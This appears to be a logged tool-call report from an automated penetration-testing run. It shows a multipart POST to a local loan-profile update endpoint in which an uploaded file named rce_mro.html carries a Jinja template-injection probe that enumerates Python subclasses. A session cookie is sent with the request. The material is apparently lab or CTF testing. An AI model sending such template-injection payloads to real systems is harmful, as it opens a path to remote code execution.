# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-2
- **Call ID**: 3EL9J7KueTyZh5WjFUsmivATZ2U

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: |-
    ------MroBoundary
    Content-Disposition: form-data; name="name"

    John
    ------MroBoundary
    Content-Disposition: form-data; name="lastname"

    Doe
    ------MroBoundary
    Content-Disposition: form-data; name="email"

    john@example.com
    ------MroBoundary
    Content-Disposition: form-data; name="loan_amount"

    10000.0
    ------MroBoundary
    Content-Disposition: form-data; name="loan_term_months"

    60
    ------MroBoundary
    Content-Disposition: form-data; name="monthly_payment"

    212.47
    ------MroBoundary
    Content-Disposition: form-data; name="image_profile"; filename="rce_mro.html"
    Content-Type: text/html

    {{''.__class__.__mro__[1].__subclasses__()}}
    ------MroBoundary--
content-type: multipart/form-data; boundary=----MroBoundary
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: success
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32788/update_profile
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32788/update_profile)
[info] request packet (1011 bytes):
POST /update_profile HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: multipart/form-data; boundary=----MroBoundary
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4
Content-Length: 673

------MroBoundary
Content-Disposition: form-data; name="name"

John
------MroBoundary
Content-Disposition: form-data; name="lastname"

Doe
------MroBoundary
Content-Disposition: form-data; name="email"

john@example.com
------MroBoundary
Content-Disposition: form-data; name="loan_amount"

10000.0
------MroBoundary
Content-Disposition: form-data; name="loan_term_months"

60
------MroBoundary
Content-Disposition: form-data; name="monthly_payment"

212.47
------MroBoundary
Content-Disposition: form-data; name="image_profile"; filename="rce_mro.html"
Content-Type: text/html

{{''.__class__.__mro__[1].__subclasses__()}}
------MroBoundary--

[info] remote 127.0.0.1:32788 is open
[info] dns: 218ns, connect: 252.924µs, server: 16.066633ms, total: 16.845766ms
[info] response: HTTP/1.1 200 OK (body size: 5240)
[info] request packet [size:1011] saved to /home/djx/yakit-projects/temp/http-request-3822424172.txt
[info] response packet [size:5484] saved to /home/djx/yakit-projects/temp/http-response-4024271611.txt
[info] response packet too large (5484 bytes), skip inline printing, see pattern match results below and saved file
[info] searching keyword pattern: success
``````````

## STDERR

(empty)
